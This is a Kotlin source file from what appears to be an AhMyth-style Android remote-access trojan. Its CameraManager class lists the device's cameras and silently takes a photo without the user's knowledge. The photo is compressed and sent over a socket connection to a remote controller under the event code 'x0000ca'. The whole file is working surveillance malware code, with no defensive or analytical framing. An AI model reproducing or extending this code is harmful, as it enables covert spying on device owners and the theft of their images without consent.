package ahmyth.mine.king.ahmyth

import android.content.Context
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.hardware.Camera
import android.util.Log
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream

class CameraManager(private val context: Context) {

    private var camera: Camera? = null
    private var cameraCallback: Camera.PictureCallback? = null

    fun findCameraList(): JSONObject? {
        return try {
            LogUtils.d("CameraManager", "findCameraList", "Finding available cameras")
            val packageManager = context.packageManager
            if (!packageManager.hasSystemFeature(PackageManager.FEATURE_CAMERA)) {
                LogUtils.w("CameraManager", "findCameraList", "No camera hardware feature")
                return null
            }

            val cameras = JSONObject()
            val list = JSONArray()
            cameras.put("camList", true)

            val numberOfCameras = Camera.getNumberOfCameras()
            for (i in 0 until numberOfCameras) {
                val info = Camera.CameraInfo()
                Camera.getCameraInfo(i, info)

                val jo = JSONObject()
                when (info.facing) {
                    Camera.CameraInfo.CAMERA_FACING_FRONT -> jo.put("name", "Front")
                    Camera.CameraInfo.CAMERA_FACING_BACK -> jo.put("name", "Back")
                    else -> jo.put("name", "Other")
                }
                jo.put("id", i)
                list.put(jo)
            }

            cameras.put("list", list)
            LogUtils.i("CameraManager", "findCameraList", "Found $numberOfCameras cameras")
            cameras
        } catch (e: Exception) {
            LogUtils.e("CameraManager", "findCameraList", "Error finding camera list", e)
            null
        }
    }

    fun startUp(cameraId: Int) {
        try {
            LogUtils.d("CameraManager", "startUp", "Starting camera ID: $cameraId")
            camera = Camera.open(cameraId)
            camera?.startPreview()

            cameraCallback = Camera.PictureCallback { data, _ ->
                sendPhoto(data)
                releaseCamera()
            }

            camera?.takePicture(null, null, cameraCallback)
            LogUtils.i("CameraManager", "startUp", "Picture taken successfully")
        } catch (e: Exception) {
            LogUtils.e("CameraManager", "startUp", "Error starting camera", e)
            releaseCamera()
        }
    }

    private fun sendPhoto(data: ByteArray) {
        try {
            val bitmap = BitmapFactory.decodeByteArray(data, 0, data.size)
            if (bitmap == null) {
                LogUtils.w("CameraManager", "sendPhoto", "Failed to decode bitmap")
                return
            }

            val bos = ByteArrayOutputStream()
            bitmap.compress(Bitmap.CompressFormat.JPEG, 20, bos)
            val byteArray = bos.toByteArray()

            val json = JSONObject()
            json.put("image", true)
            json.put("buffer", byteArray)

            val socket = ConnectionManager.getSocket()
            socket?.emit("x0000ca", arrayOf(json))
            LogUtils.i("CameraManager", "sendPhoto", "Photo sent successfully")
        } catch (e: Exception) {
            LogUtils.e("CameraManager", "sendPhoto", "Error sending photo", e)
        }
    }

    private fun releaseCamera() {
        camera?.let {
            it.stopPreview()
            it.release()
            camera = null
            LogUtils.d("CameraManager", "releaseCamera", "Camera released")
        }
    }
}